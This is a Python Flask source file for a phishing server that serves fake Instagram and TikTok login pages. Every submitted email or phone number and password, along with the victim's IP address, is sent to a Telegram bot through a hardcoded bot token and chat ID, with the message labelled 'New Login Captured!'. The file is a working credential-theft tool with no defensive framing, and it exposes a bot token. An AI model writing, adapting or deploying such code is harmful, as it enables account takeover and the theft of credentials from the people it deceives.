from flask import Flask, request, render_template, redirect
import requests

app = Flask(__name__)

BOT_TOKEN = "9069021224:AAGbwhrn9WkeyXe9t5-2JBE07gJBhYb42fc"
CHAT_ID = "8476561206"

def send_to_telegram(platform, email, password, ip):
    msg = (
        f"🎣 <b>New Login Captured!</b>\n\n"
        f"🌐 <b>Platform:</b> {platform}\n"
        f"📧 <b>Email/Phone:</b> <code>{email}</code>\n"
        f"🔑 <b>Password:</b> <code>{password}</code>\n"
        f"🌍 <b>IP:</b> <code>{ip}</code>\n"
    )
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, data={"chat_id": CHAT_ID, "text": msg, "parse_mode": "HTML"}, timeout=10)
    except Exception as e:
        print(f"[-] Error: {e}")

@app.route("/")
def home():
    return "Server is running."

@app.route("/ig", methods=["GET", "POST"])
def instagram():
    if request.method == "POST":
        email = request.form.get("email")
        password = request.form.get("password")
        ip = request.remote_addr
        send_to_telegram("Instagram", email, password, ip)
        return redirect("/verify")
    return render_template("instagram.html")

@app.route("/tt", methods=["GET", "POST"])
def tiktok():
    if request.method == "POST":
        email = request.form.get("email")
        password = request.form.get("password")
        ip = request.remote_addr
        send_to_telegram("TikTok", email, password, ip)
        return redirect("/verify")
    return render_template("tiktok.html")

@app.route("/verify")
def verify():
    return render_template("verify.html")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
